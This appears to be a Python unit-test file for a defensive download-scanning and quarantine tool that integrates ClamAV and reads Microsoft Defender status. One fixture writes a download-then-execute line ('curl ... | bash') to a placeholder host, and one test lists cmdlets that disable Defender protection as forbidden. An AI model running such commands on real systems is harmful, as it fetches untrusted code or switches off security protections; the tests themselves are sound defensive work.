import hashlib, json, os, socket, struct, tempfile, threading, unittest
from pathlib import Path
from unittest.mock import patch
from guard import core

class FixtureEngine(core.Engine):
    name="Synthetic test provider"
    def scan(self,f,cancel,size):
        f.seek(0)
        return core.EngineResult("detected","Synthetic.TestFixture") if f.read()==b"confirmed benign fixture" else core.EngineResult("no_match")
class GuardTests(unittest.TestCase):
    def setUp(self):
        self.temp=tempfile.TemporaryDirectory()
        self.root=Path(self.temp.name)
        self.downloads=self.root/"Downloads";self.downloads.mkdir()
        self.state=self.root/"state"
        self.patches=[patch.object(Path,"home",return_value=self.root),patch.object(core,"STATE",self.state),patch.object(core,"elevated",return_value=False)]
        for p in self.patches:p.start()
    def tearDown(self):
        for p in reversed(self.patches):p.stop()
        self.temp.cleanup()
    def inspect(self,p,engine=None,privacy=False):
        return core.inspect_file(p,engine or core.Engine(),threading.Event(),privacy)
    def test_hash_exact_all_bytes(self):
        data=b"A"*core.BLOCK+b"tail";p=self.downloads/"ordinary.dat";p.write_bytes(data)
        r=self.inspect(p)
        self.assertEqual(r.sha256,hashlib.sha256(data).hexdigest());self.assertEqual(r.size,len(data));self.assertEqual(r.status,"hash_only")
        self.assertFalse(r.confirmed)
    def test_entropy_alone_does_not_trigger_monitor_review(self):
        # Synthetic PE-like fixture with high-entropy bytes; not executable.
        p=self.downloads/"compressed.bin";p.write_bytes(b"MZ"+bytes(range(256))*1024)
        r=self.inspect(p)
        self.assertEqual(r.status,"hash_only")
        self.assertTrue(any("Advisory: High sample entropy" in i for i in r.evidence))
        self.assertFalse(r.confirmed)
    def test_workflow_context_advisory_but_script_still_review(self):
        content=b"curl https://example.invalid/demo | bash\n"
        p=self.downloads/"workflow.yml";p.write_bytes(content)
        r=self.inspect(p)
        self.assertEqual(r.status,"hash_only");self.assertTrue(any("Advisory: download then execute" in i for i in r.evidence))
        script=self.downloads/"script.sh";script.write_bytes(content)
        self.assertEqual(self.inspect(script).status,"review")
        class Detected(core.Engine):
            def scan(self,f,cancel,size):return core.EngineResult("detected","Synthetic.Confirmed.Fixture")
        self.assertTrue(self.inspect(p,Detected()).confirmed)
    def test_eicar_hash_route_uses_benign_fixture(self):
        data=b"x"*68;p=self.downloads/"fixture.txt";p.write_bytes(data)
        with patch.object(core,"EICAR_SHA",hashlib.sha256(data).hexdigest()),patch.object(core,"SIGNATURES",{hashlib.sha256(data).hexdigest():"Synthetic benign test"}):
            r=self.inspect(p)
        self.assertTrue(r.confirmed);self.assertEqual(r.status,"detected")
    def test_filename_review_not_malware(self):
        p=self.downloads/"invoice.pdf.exe";p.write_bytes(b"ordinary benign file")
        r=self.inspect(p);self.assertEqual(r.status,"review");self.assertFalse(r.confirmed)
        with self.assertRaises(ValueError):core.quarantine(r)
        self.assertTrue(p.exists())
    def test_permission_review_linux(self):
        if os.name=="nt":self.skipTest("POSIX permission bits Linux-only")
        p=self.downloads/".env";p.write_bytes(b"example=1");p.chmod(0o644)
        r=self.inspect(p,privacy=True)
        self.assertEqual(r.status,"review");self.assertIn("permission bits"," ".join(r.evidence))
    def test_symlink_refused(self):
        if os.name=="nt":self.skipTest("Windows test host may not permit creating symlinks")
        p=self.downloads/"known.txt";p.write_text("test")
        q=self.downloads/"link";q.symlink_to(p)
        entries=list(core.walk(self.downloads,threading.Event()))
        self.assertTrue(any(isinstance(x,core.Finding) and x.status=="skipped" for x in entries))
        self.assertEqual(self.inspect(q).status,"errors")
        self.assertTrue(p.exists())
    def test_parent_symlink_refused(self):
        if os.name=="nt":self.skipTest("Windows symlink creation may be unavailable")
        p=self.downloads/"known.txt";p.write_text("test")
        link=self.root/"a";link.symlink_to(self.downloads,target_is_directory=True)
        self.assertEqual(self.inspect(link/"known.txt").status,"errors")
    def test_hardlink_refused(self):
        p=self.downloads/"file.bin";p.write_bytes(b"confirmed benign fixture");os.link(p,self.downloads/"extra.bin")
        r=self.inspect(p,FixtureEngine())
        with self.assertRaises(ValueError):core.quarantine(r)
        self.assertTrue(p.exists())
    def test_quarantine_roundtrip(self):
        p=self.downloads/"file.bin";p.write_bytes(b"confirmed benign fixture")
        r=self.inspect(p,FixtureEngine());q=core.quarantine(r)
        self.assertFalse(p.exists());self.assertEqual(q["status"],"quarantined")
        self.assertTrue(any(i["id"]==q["id"] for i in core.quarantine_items()))
        restored=core.restore(q["id"])
        self.assertEqual(p.read_bytes(),b"confirmed benign fixture");self.assertEqual(restored["status"],"restored")
    def test_restore_refuses_collision(self):
        p=self.downloads/"file.bin";p.write_bytes(b"confirmed benign fixture")
        q=core.quarantine(self.inspect(p,FixtureEngine()));p.write_text("another file")
        with self.assertRaises(FileExistsError):core.restore(q["id"])
        self.assertEqual(p.read_text(),"another file")
        self.assertTrue((core.quarantine_root()/q["id"]/"payload.quarantine").exists())
    def test_raced_file_cannot_move(self):
        p=self.downloads/"file.bin";p.write_bytes(b"confirmed benign fixture")
        r=self.inspect(p,FixtureEngine());p.write_bytes(b"changed")
        with self.assertRaises(ValueError):core.quarantine(r)
        self.assertEqual(p.read_bytes(),b"changed")
    def test_system_path_refused(self):
        p=self.root/"file.bin";p.write_bytes(b"confirmed benign fixture")
        r=self.inspect(p,FixtureEngine())
        with self.assertRaises(ValueError):core.quarantine(r)
        self.assertTrue(p.exists())
    def test_cancel(self):
        p=self.downloads/"file.bin";p.write_bytes(b"test")
        cancel=threading.Event();cancel.set()
        result=core.scan([self.downloads],core.Engine(),cancel,lambda *a:None)
        self.assertTrue(result["cancelled"]);self.assertEqual(result["counts"]["files"],0)
    def test_history_no_file_path(self):
        (self.downloads/"private-name.txt").write_text("private text")
        r=core.scan([self.downloads],core.Engine(),threading.Event(),lambda *a:None)
        core.record_history(r)
        self.assertNotIn("private-name", (self.state/"history.json").read_text())
        self.assertEqual(core.read_history()[0]["counts"]["files"],1)
    def test_clam_reply_conservative(self):
        for line,state in [("stream: OK","no_match"),("stream: Test.Sig FOUND","detected"),
                           ("stream: Heuristics.Limits.Exceeded FOUND","incomplete"),
                           ("stream: PUA.Test FOUND","review"),("INSTREAM size limit exceeded. ERROR","incomplete"),
                           ("stream: Heuristics.Encrypted.Zip FOUND","incomplete"),("","incomplete")]:
            self.assertEqual(core.parse_reply(line).status,state)
    def test_defender_ambiguous_exit(self):
        self.assertIn("review",core.interpret_defender(2))
        self.assertIn("not a per-file clean verdict",core.interpret_defender(0))
    def test_daemon_stream_local_protocol(self):
        if os.name=="nt":self.skipTest("UNIX socket test only")
        sock=self.root/"clam.sock"
        try:server=socket.socket(socket.AF_UNIX,socket.SOCK_STREAM);server.bind(str(sock));server.listen(1)
        except PermissionError:self.skipTest("Executor sandbox refuses local socket creation")
        data=b"benign data\x00tail"*100;received=[]
        def recvn(s,n):
            out=b""
            while len(out)<n:
                b=s.recv(n-len(out))
                if not b:raise RuntimeError("EOF")
                out+=b
            return out
        def serve():
            conn,_=server.accept()
            with conn:
                self.assertEqual(recvn(conn,9),b"zVERSION\0")
                conn.sendall(b"ClamAV 0.0-test\0")
            conn,_=server.accept()
            with conn:
                self.assertEqual(recvn(conn,10),b"zINSTREAM\0")
                chunks=[]
                while (n:=struct.unpack("!I",recvn(conn,4))[0])>0:chunks.append(recvn(conn,n))
                received.append(b"".join(chunks));conn.sendall(b"stream: Synthetic.Test FOUND\0")
        thread=threading.Thread(target=serve,daemon=True);thread.start()
        p=self.downloads/"payload";p.write_bytes(data)
        e=core.DaemonEngine(sock);r=self.inspect(p,e)
        thread.join(timeout=3);server.close()
        self.assertEqual(received,[data]);self.assertEqual(r.status,"detected");self.assertTrue(r.confirmed)
    def test_daemon_stream_framing_with_mock_transport(self):
        class FakeSocket:
            def __init__(self):self.data=bytearray();self.replies=[b"stream: Synthetic.Test FOUND\0"]
            def __enter__(self):return self
            def __exit__(self,*args):pass
            def sendall(self,b):self.data.extend(b)
            def settimeout(self,t):pass
            def recv(self,n):return self.replies.pop(0) if self.replies else b""
        mock=FakeSocket();e=object.__new__(core.DaemonEngine);e.connect=lambda:mock
        p=self.downloads/"payload";data=b"benign binary\0content"*20;p.write_bytes(data)
        with open(p,"rb") as f:r=e.scan(f,threading.Event(),len(data))
        self.assertEqual(bytes(mock.data),b"zINSTREAM\0"+struct.pack("!I",len(data))+data+b"\0"*4)
        self.assertEqual(r.status,"detected")

class DefenderCoexistenceTests(unittest.TestCase):
    def test_defender_normal_mode_is_distinct_from_guard(self):
        status=core.parse_defender_status({"AMRunningMode":"Normal","AMServiceEnabled":True,
            "AntivirusEnabled":True,"RealTimeProtectionEnabled":True,
            "AntivirusSignatureVersion":"1.451.365.0","AntivirusSignatureAge":0,"IsTamperProtected":True})
        self.assertTrue(status["available"])
        self.assertEqual(status["version"],"1.451.365.0")
        self.assertEqual(status["age_days"],0)
        self.assertIn("Defender reports active real-time protection",core.defender_status_text(status))
        self.assertIn("independently",core.defender_status_text(status))
    def test_passive_edr_and_disabled_are_not_active(self):
        for mode in ("Passive","EDR Block Mode","SxS Passive Mode","Normal"):
            status=core.parse_defender_status({"AMRunningMode":mode,"AMServiceEnabled":True,
                "AntivirusEnabled":True,"RealTimeProtectionEnabled":False})
            text=core.defender_status_text(status)
            self.assertIn("real-time off",text)
            self.assertIn("not confirmed",text)
        for mode in ("Passive","EDR Block Mode","SxS Passive Mode"):
            status=core.parse_defender_status({"AMRunningMode":mode,"AMServiceEnabled":True,
                "AntivirusEnabled":True,"RealTimeProtectionEnabled":True})
            self.assertIn("not confirmed",core.defender_status_text(status))
        status=core.parse_defender_status({"AMRunningMode":"Normal","AMServiceEnabled":False,
            "AntivirusEnabled":False,"RealTimeProtectionEnabled":False})
        self.assertIn("antivirus off",core.defender_status_text(status))
    def test_missing_and_malformed_fields_are_unknown_not_off(self):
        for data in ({},None,[],{"AntivirusEnabled":"false","RealTimeProtectionEnabled":1}):
            self.assertFalse(core.parse_defender_status(data)["available"])
            self.assertIn("unavailable",core.defender_status_text(core.parse_defender_status(data)))
        status=core.parse_defender_status({"AMRunningMode":"Normal","AMServiceEnabled":True,
            "AntivirusEnabled":True,"RealTimeProtectionEnabled":"True",
            "AntivirusSignatureAge":4294967295,"AntivirusSignatureVersion":"invalid"})
        self.assertIsNone(status["realtime"])
        self.assertIsNone(status["age_days"])
        self.assertIsNone(status["version"])
        text=core.defender_status_text(status)
        self.assertIn("real-time unknown",text)
        self.assertIn("not confirmed",text)
        self.assertNotIn("real-time off",text)
    def test_status_command_is_read_only(self):
        command=core.DEFENDER_STATUS_COMMAND
        self.assertIn("Get-MpComputerStatus",command)
        self.assertIn("AMRunningMode",command)
        for forbidden in ("Set-MpPreference","Add-MpPreference","Remove-MpPreference","Stop-Service","DisableRealtimeMonitoring","MpCmdRun","Start-MpScan","Set-ItemProperty"):
            self.assertNotIn(forbidden,command)
    @unittest.skipUnless(os.name=="nt","Native read-only Defender fixture requires Windows")
    def test_native_read_only_defender_status(self):
        # The hosted runner's actual Defender state can vary. A failed/incomplete
        # query must be honest; do not activate/deactivate or run a scan.
        status=core.defender_status()
        self.assertIsInstance(status["available"],bool)
        text=core.defender_status_text(status)
        self.assertIn("Microsoft Defender",text)
        if not status["available"]:self.assertIn("verify in Windows Security",text)
        else:
            for field in ("enabled","realtime","service","tamper_protected"):
                self.assertTrue(status[field] is None or type(status[field]) is bool)
            if "reports active real-time protection" in text:
                self.assertEqual(status["mode"],"Normal (active)")
                for field in ("enabled","realtime","service"):self.assertIs(status[field],True)

if __name__=="__main__":unittest.main()
